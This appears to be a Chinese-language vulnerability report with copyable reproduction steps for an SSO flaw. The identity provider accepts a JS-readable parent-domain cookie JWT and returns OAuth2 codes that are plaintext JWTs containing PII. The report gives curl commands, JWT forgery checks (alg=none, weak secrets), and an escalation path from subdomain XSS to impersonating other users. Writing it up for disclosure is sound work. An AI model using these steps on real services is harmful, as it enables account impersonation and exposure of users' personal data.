# SSO IdP 信任 JS 可读 Cookie 中的 JWT → 无交互签发含 PII 的 OAuth2 code

## 一句话
IdP 的 `/authorization` 把 `Cookie: auth._token.local=<member JWT>` 直接当登录态，
302 回 `redirect_uri?code=<JWT>`；而这个 Cookie 由前端用 `document.cookie` 写入
（非 HttpOnly、Domain=父域、90 天），code 又是明文 JWT，email/姓名/userId 直接进 URL。

## 链路三要素
1. **凭据可自由获取**：webapi 自助注册即发 member JWT（无审核、无邀请码）。
2. **凭据存放过宽**：`document.cookie = auth._token.local=<JWT>; path=/; domain=.<brand>; secure; expires=90d`
   → 任何 `*.<brand>` 子域的脚本/XSS/被接管子域都能读。
3. **信任口径过宽 + code 明文**：`/authorization` 不校验交互、不要求 MFA，
   直接把该 JWT 转成 RP 的 authorization code；code 是 HS256 JWT，payload 含 PII。

## 前置条件
- HTTPS 可达 IdP（本例形如 `https://<brand>-auth-service.services.<brand>/authorization`）。
- 一个有效 member JWT（自助注册可得；或从任意子域 XSS 窃取）。
- public `client_id` 与精确 `redirect_uri`（均从前端 JS / SSO 跳转 Location 获取）。
- 本机有 TUN/全局代理时用 `--noproxy '*'`。

## 复现（逐条可抄）

### 1) 自助注册取 JWT
```bash
curl -sS --noproxy '*' -X POST 'https://webapi.<brand>/api/auth/register/email' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<TEST_ACCOUNT_EMAIL>","password":"<REDACTED>","first_name":"Wei","last_name":"Test","country":"JP"}'
```
解响应中 JWT 的 payload，确认 `scope` 含 `MEMBER`，记录 `exp`。

### 2) 取证 Cookie 作用域（写报告的决定性证据）
```bash
# 前端 chunk 里定位写入点
grep -oE '.{0,80}auth\._token\.local.{0,120}' main-*.js
# 期望看到：document.cookie=`auth._token.local=${e}; path=/; domain=${cookieDomain}; secure; expires=...`
# 且无 HttpOnly；cookieDomain 为 ".+<brand>"
```

### 3) 用裸 JWT 打 IdP
```bash
JWT='<member JWT>'
CLIENT_ID='<public client id>'
REDIRECT="https://<rp-host>/oauth2/callback"
CODE_URL=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$REDIRECT")

curl -sk --noproxy '*' -D - -o /dev/null \
  -H "Cookie: auth._token.local=$JWT" \
  "https://<idp>/authorization?client_id=$CLIENT_ID&redirect_uri=$CODE_URL&response_type=code&state=$(date +%s)"
```
成立判据：
```
HTTP/1.1 302 Found
Location: https://<rp-host>/oauth2/callback?code=eyJ...&state=...
```
失败判据：
```
Location: https://www.<brand>/auth?returnTo=...
```

### 4) 解 code 证明 PII 泄露
```bash
CODE='<code 参数值>'
echo "$CODE" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null
```
输出应含：
```json
{"client_id":"...","redirect_uri":"...","userId":"...","userFirstName":"...",
 "userLastName":"...","email":"...","uniqueId":"...","iat":...,"exp":...,"iss":"..."}
```
说明：code 只有 ~60s 有效期，但已经落在 URL 上——浏览器历史、Referer 头、
反向代理/网关 access log、截图、客服工单都可留存。

### 5) 伪造对照（务必做，避免结论写错）
对同一 cookie 做四种变异：改 payload 保留原签名 / `alg=none` / HS256 空密钥 / HS256 弱口令。
期望全部 `302 -> https://www.<brand>/auth?returnTo=...`（不发 code）。
→ 说明**签名校验有效**，问题是"把 JS 可读 cookie 当认证凭据 + code 明文承载 PII"，不是 JWT 可伪造。

## 影响与升级路径
- 直接：任意自助注册用户即可以"IdP 认可的身份"进入 RP，绕过 RP 侧 SSO-only / reCAPTCHA 限制。
- 横向：任一 `*.<brand>` 子域 XSS / 可控子域 → 读父域 cookie → 换他人 SSO code → 以他人身份进入 RP。
- PII：email、姓名、内部 userId、uniqueId 全部明文出现在 URL。
- 若要继续验证 RP：用 code 换 token 属于 RP 行为，需另测；本条结论不依赖它。

## 失败原因清单
| 现象 | 原因 |
|---|---|
| 302 回 `/auth?returnTo=` | Cookie 名错 / 带 Bearer 前缀 / JWT 过期 / scope 不含 MEMBER |
| 400 invalid_client | client_id 不匹配 |
| 400 invalid redirect_uri | redirect_uri 非逐字匹配（编码、末尾斜杠） |
| 401/403 | IdP 改从 localStorage/Authorization 头取票 |
| 302 有 code 但 RP 拒绝 | RP 侧校验/one-time code 已消费，不影响 IdP 结论 |